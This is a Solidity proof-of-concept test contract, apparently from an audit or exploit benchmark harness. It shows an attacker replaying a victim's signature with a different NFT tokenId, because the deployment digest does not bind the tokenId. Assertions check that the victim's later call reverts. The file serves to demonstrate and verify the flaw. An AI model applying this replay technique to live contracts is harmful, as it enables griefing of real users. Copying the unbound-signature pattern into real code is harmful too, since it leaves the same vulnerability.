// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9005_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        string memory prop = "proposal";
        string memory url = "https://example.com";

        // Victim signs a deployment request; digest does not bind tokenId
        bytes32 pid1 = keccak256("pid1");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid1, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Probe before: victim legitimately creates agent with tokenId 1
        bytes32 pid0 = keccak256("pid0");
        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid0, prop, address(0), url, 1
        );
        vm.prank(victim);
        bool okBefore = _probe("nftGrief", address(blueprint), dataBefore);
        assertTrue(okBefore, "probe before failed");

        // Attacker replays victim's signature with a different tokenId (2)
        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(pid1, prop, address(0), url, sig, 2);

        // Probe after: victim's fresh operation with tokenId 2 now reverts
        bytes32 pid2 = keccak256("pid2");
        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid2, prop, address(0), url, 2
        );
        vm.prank(victim);
        bool okAfter = _probe("nftGrief", address(blueprint), dataAfter);
        assertFalse(okAfter, "probe after should fail");
    }
}
